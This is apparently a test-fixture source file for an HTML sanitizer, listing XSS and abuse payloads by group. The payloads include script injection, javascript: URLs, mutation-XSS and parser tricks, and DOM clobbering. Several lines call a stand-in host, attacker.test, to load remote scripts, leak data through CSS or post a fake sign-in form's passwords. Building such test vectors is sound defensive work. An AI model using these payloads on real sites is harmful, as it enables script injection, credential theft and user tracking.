// SPDX-License-Identifier: AGPL-3.0-only

// XSS and abuse vectors. `__X__` is replaced by a call that reports execution in the browser
// harness (`parent.__hit("<id>")`); the static oracle does not need it.

export interface Vector {
  id: string;
  group:
    | 'script'
    | 'handler'
    | 'url'
    | 'svg-math'
    | 'css'
    | 'navigation'
    | 'phishing'
    | 'mxss'
    | 'parser'
    | 'privacy'
    | 'clobbering';
  html: string;
}

const v: [Vector['group'], string, string][] = [
  ['script', 'script-tag', `<script>__X__</script>`],
  ['script', 'script-src', `<SCRIPT SRC=https://attacker.test/x.js></SCRIPT>`],
  ['script', 'script-split', `<scr<script>ipt>__X__</scr</script>ipt>`],
  ['script', 'iframe-srcdoc', `<iframe srcdoc="&lt;script&gt;__X__&lt;/script&gt;"></iframe>`],
  ['script', 'iframe-js', `<iframe src="javascript:__X__"></iframe>`],
  ['script', 'object-data', `<object data="javascript:__X__"></object>`],
  ['script', 'embed-src', `<embed src="javascript:__X__">`],
  ['script', 'template', `<template><img src=x onerror="__X__"></template>`],
  ['handler', 'img-onerror', `<img src=x onerror="__X__">`],
  ['handler', 'img-onerror-upper', `<IMG SRC=x ONERROR="__X__">`],
  ['handler', 'body-onload', `<body onload="__X__">`],
  ['handler', 'svg-onload', `<svg onload="__X__"></svg>`],
  ['handler', 'details-ontoggle', `<details open ontoggle="__X__"><summary>x</summary></details>`],
  ['handler', 'input-autofocus', `<input autofocus onfocus="__X__">`],
  ['handler', 'video-source-onerror', `<video><source onerror="__X__"></video>`],
  ['handler', 'marquee-onstart', `<marquee onstart="__X__">x</marquee>`],
  ['handler', 'slash-separator', `<img/src=x/onerror="__X__">`],
  ['url', 'a-javascript', `<a href="javascript:__X__">click</a>`],
  ['url', 'a-javascript-case', `<a href="JaVaScRiPt:__X__">click</a>`],
  ['url', 'a-javascript-entity', `<a href="&#x6A;avascript&colon;__X__">click</a>`],
  ['url', 'a-javascript-tab', `<a href="jav&#x09;ascript:__X__">click</a>`],
  ['url', 'a-javascript-space', `<a href=" &#14; javascript:__X__">click</a>`],
  ['url', 'a-vbscript', `<a href="vbscript:msgbox(1)">click</a>`],
  [
    'url',
    'a-data-html',
    `<a href="data:text/html;base64,PHNjcmlwdD5hbGVydCgxKTwvc2NyaXB0Pg==">click</a>`,
  ],
  ['url', 'img-src-js', `<img src="javascript:__X__">`],
  ['url', 'button-formaction', `<button formaction="javascript:__X__">go</button>`],
  [
    'url',
    'area-href',
    `<map name=m><area shape=rect coords=0,0,100,100 href="javascript:__X__"></map><img usemap=#m src=x>`,
  ],
  [
    'svg-math',
    'svg-a-xlink',
    `<svg><a xlink:href="javascript:__X__"><text x=20 y=20>click</text></a></svg>`,
  ],
  [
    'svg-math',
    'svg-animate-href',
    `<svg><a><animate attributeName=href values="javascript:__X__"/><text x=20 y=20>click</text></a></svg>`,
  ],
  [
    'svg-math',
    'svg-set-href',
    `<svg><a><set attributeName=href to="javascript:__X__"/><text x=20 y=20>click</text></a></svg>`,
  ],
  ['svg-math', 'svg-script', `<svg><script href="data:,__X__"/></svg>`],
  [
    'svg-math',
    'svg-foreignobject',
    `<svg><foreignObject><iframe src="javascript:__X__"></iframe></foreignObject></svg>`,
  ],
  [
    'svg-math',
    'svg-use-data',
    `<svg><use href="data:image/svg+xml;base64,PHN2ZyBpZD0neCcgeG1sbnM9J2h0dHA6Ly93d3cudzMub3JnLzIwMDAvc3ZnJz48aW1hZ2UgaHJlZj0nMScgb25lcnJvcj0nYWxlcnQoMSknLz48L3N2Zz4=#x"/></svg>`,
  ],
  ['svg-math', 'math-href', `<math href="javascript:__X__">click</math>`],
  [
    'svg-math',
    'math-maction',
    `<math><maction actiontype="statusline" xlink:href="javascript:__X__">click</maction></math>`,
  ],
  ['css', 'style-attr-js-url', `<div style="background:url(javascript:__X__)">x</div>`],
  ['css', 'style-attr-expression', `<div style="width:expression(__X__)">x</div>`],
  ['css', 'style-attr-behavior', `<div style="behavior:url(https://attacker.test/x.htc)">x</div>`],
  [
    'css',
    'style-attr-moz-binding',
    `<div style="-moz-binding:url(https://attacker.test/x.xml#xss)">x</div>`,
  ],
  ['css', 'style-import-js', `<style>@import 'javascript:__X__';</style>`],
  [
    'css',
    'style-import-remote',
    `<style>@import url(https://attacker.test/x.css);</style><p>x</p>`,
  ],
  ['css', 'style-url-js', `<style>body{background:url("javascript:__X__")}</style><p>x</p>`],
  ['css', 'style-expression', `<style>*{x:expression(__X__)}</style><p>x</p>`],
  ['css', 'style-escaped-expression', `<div style="width:exp\\72 ession(__X__)">x</div>`],
  [
    'css',
    'style-breakout',
    `<style>p{color:red}</style><style></style><img src=x onerror="__X__"></style>`,
  ],
  ['navigation', 'base-href', `<base href="https://attacker.test/"><a href="/login">login</a>`],
  [
    'navigation',
    'meta-refresh',
    `<meta http-equiv="refresh" content="0;url=https://attacker.test/">`,
  ],
  ['navigation', 'meta-refresh-js', `<meta http-equiv="refresh" content="0;url=javascript:__X__">`],
  ['navigation', 'link-stylesheet', `<link rel=stylesheet href="https://attacker.test/x.css">`],
  ['navigation', 'link-import', `<link rel=import href="https://attacker.test/x.html">`],
  [
    'phishing',
    'form-password',
    `<form action="https://attacker.test/steal" method=post><p>Session expired, sign in again</p><input name=user><input name=password type=password><button type=submit>Sign in</button></form>`,
  ],
  [
    'phishing',
    'textarea-select',
    `<select><option>a</option></select><textarea name=x>y</textarea>`,
  ],
  ['phishing', 'isindex', `<isindex action="javascript:__X__" type=image>`],
  ['mxss', 'svg-p-style', `<svg></p><style><a id="</style><img src=1 onerror=__X__>">`],
  [
    'mxss',
    'math-mglyph-style',
    `<math><mtext><table><mglyph><style><!--</style><img title="--&gt;&lt;/mglyph&gt;&lt;img&Tab;src=1&Tab;onerror=__X__&gt;">`,
  ],
  [
    'mxss',
    'form-math-mglyph',
    `<form><math><mtext></form><form><mglyph><style></math><img src onerror=__X__>`,
  ],
  [
    'mxss',
    'noscript-title',
    `<noscript><p title="</noscript><img src=x onerror=__X__>"></noscript>`,
  ],
  ['mxss', 'svg-style-img', `<svg><style><img src=x onerror=__X__></style></svg>`],
  [
    'mxss',
    'math-textarea-path',
    `<math><mi><mglyph><svg><mtext><textarea><path id="</textarea><img onerror=__X__ src=1>"></path></textarea></mtext></svg></mglyph></mi></math>`,
  ],
  ['mxss', 'noembed', `<noembed><img title="</noembed><img src onerror=__X__>"></noembed>`],
  ['mxss', 'xmp', `<xmp><img title="</xmp><img src onerror=__X__>"></xmp>`],
  [
    'mxss',
    'textarea-title',
    `<textarea><img title="</textarea><img src onerror=__X__>"></textarea>`,
  ],
  ['mxss', 'style-in-table', `<table><style><img src=x onerror=__X__></style></table>`],
  [
    'mxss',
    'select-template',
    `<select><template><style><img src=x onerror=__X__></style></template></select>`,
  ],
  [
    'mxss',
    'svg-desc-comment',
    `<svg><desc><![CDATA[</desc><img src=x onerror=__X__>]]></desc></svg>`,
  ],
  ['parser', 'comment-break', `<!--><img src=x onerror=__X__>-->`],
  ['parser', 'cdata', `<![CDATA[><img src=x onerror=__X__>]]>`],
  ['parser', 'unclosed-attr', `<img src="x" alt='<img src=x onerror=__X__>`],
  ['parser', 'null-in-scheme', `<a href="java\u0000script:__X__">click</a>`],
  ['parser', 'conditional-comment', `<!--[if gte IE 4]><script>__X__</script><![endif]-->`],
  ['parser', 'downlevel-revealed', `<![if !IE]><img src=x onerror=__X__><![endif]>`],
  [
    'privacy',
    'css-attr-exfil',
    `<style>a[href^="https://bank"]{background:url(https://attacker.test/leak)}</style><a href="https://bank.test">x</a>`,
  ],
  [
    'privacy',
    'srcset-remote',
    `<img srcset="https://attacker.test/a.png 1x, https://attacker.test/b.png 2x">`,
  ],
  ['privacy', 'a-ping', `<a href="https://ok.test/" ping="https://attacker.test/ping">x</a>`],
  [
    'privacy',
    'background-attr',
    `<table background="https://attacker.test/bg.png"><tr><td>x</td></tr></table>`,
  ],
  ['privacy', 'video-poster', `<video poster="https://attacker.test/p.png"></video>`],
  [
    'privacy',
    'font-face',
    `<style>@font-face{font-family:x;src:url(https://attacker.test/f.woff)}</style>`,
  ],
  ['clobbering', 'form-document', `<form id="document"><img name="cookie" src="cid:x"></form>`],
  [
    'clobbering',
    'img-name-getelement',
    `<img name="getElementById" src="cid:y"><a id="defaultView" href="https://x.test">x</a>`,
  ],
];

export const VECTORS: Vector[] = v.map(([group, id, html]) => ({ group, id, html }));
